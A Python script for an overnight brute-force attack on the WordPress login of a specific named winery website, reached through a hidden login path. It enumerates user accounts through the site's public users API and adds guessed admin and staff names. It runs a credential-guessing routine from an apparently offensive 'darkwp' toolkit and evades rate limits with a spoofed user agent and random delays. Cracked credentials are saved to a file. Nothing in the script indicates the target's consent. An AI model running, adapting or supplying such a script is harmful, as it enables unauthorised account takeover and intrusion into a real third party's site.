#!/usr/bin/env python3
# overnight_cred.py — rnwinery gece koşusu: tier36 login brute (gizli login URL ile)
import os, sys, time, json, random

DW = os.path.expanduser("~/darkwp")
os.chdir(DW)
sys.path.insert(0, DW)

os.environ.setdefault("DARKWP_CRED_MAX", "330")
os.environ.setdefault("DARKWP_CRED_BATCH", "25")
os.environ["DARKWP_LOGIN_PATH"] = os.environ.get("DARKWP_LOGIN_PATH", "rnwinerymanager/")

import requests
from urllib3.exceptions import InsecureRequestWarning
requests.packages.urllib3.disable_warnings(InsecureRequestWarning)

import darkwp as dw  # noqa
from agents import tier36 as t36  # noqa

TARGET = "https://www.rnwinery.co.il"
PRIO = ["sitemanagerachordrnwinery", "rnwinerymanager", "managerseo", "david-rnwinery", "noa-rnwinery"]
UA = "Mozilla/5.0 (Linux; Android 14; SM-S911B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36"


class Http:
    def request(self, url, method="GET", data=None, headers=None, timeout=None, **kw):
        h = {"User-Agent": UA}
        if headers:
            h.update(headers)
        for attempt in range(4):
            try:
                r = requests.request(method, url, data=data, headers=h,
                                     timeout=timeout or 25, verify=False)
                if r.status_code == 429:
                    time.sleep(8 + attempt * 5)
                    continue
                time.sleep(random.uniform(0.7, 1.6))
                return r
            except Exception:
                time.sleep(3 + attempt * 3)
        return None


class Bus:
    def __init__(self):
        self.target = TARGET
        self.host = "www.rnwinery.co.il"
        self.links = []
        self.login_forms = []
        self.data = {"tech": ["WordPress"]}

    def log(self, m):
        print(m, flush=True)

    def log_error(self, w, e):
        print("ERR", w, e, flush=True)

    def add_finding(self, name, sev, url="", detail="", evidence="", exploited=False,
                    how="", category="", confidence="", verification=None):
        print("FINDING:", sev, name, url, detail, flush=True)
        try:
            with open("overnight_result.json", "a", encoding="utf-8") as f:
                f.write(json.dumps({"finding": name, "sev": sev, "url": url,
                                    "detail": detail, "evidence": evidence,
                                    "exploited": exploited}, ensure_ascii=False) + "\n")
        except Exception:
            pass


def get_users(h):
    us = []
    try:
        r = h.request(TARGET + "/wp-json/wp/v2/users?per_page=100")
        if r is not None and r.status_code == 200:
            for x in (r.json() or []):
                s = x.get("slug") or x.get("name")
                if s:
                    us.append(s)
    except Exception as e:
        print("users hata:", e, flush=True)
    return us


def one_round(h, idx):
    bus = Bus()
    us = get_users(h)
    print("[r%d] wp-json users (%d): %s" % (idx, len(us), us[:12]), flush=True)
    final = []
    for u in PRIO + us + ["admin", "administrator", "wpadmin", "info"]:
        if u and u not in final:
            final.append(u)
    bus.data["wp_users"] = final
    creds = t36._cred_attack(bus, h)
    print("[r%d] CREDS: %s" % (idx, creds), flush=True)
    if creds:
        with open("overnight_creds.json", "w", encoding="utf-8") as f:
            json.dump(creds, f, ensure_ascii=False)
        return creds
    return None


def main():
    print("== OVERNIGHT START", time.strftime("%Y-%m-%d %H:%M:%S"), flush=True)
    h = Http()
    for rnd in range(1, 4):
        print("===== ROUND", rnd, time.strftime("%H:%M:%S"), flush=True)
        try:
            c = one_round(h, rnd)
        except Exception as e:
            import traceback
            traceback.print_exc()
            c = None
        if c:
            break
        time.sleep(120)
    print("== OVERNIGHT DONE", time.strftime("%Y-%m-%d %H:%M:%S"), flush=True)


if __name__ == "__main__":
    main()
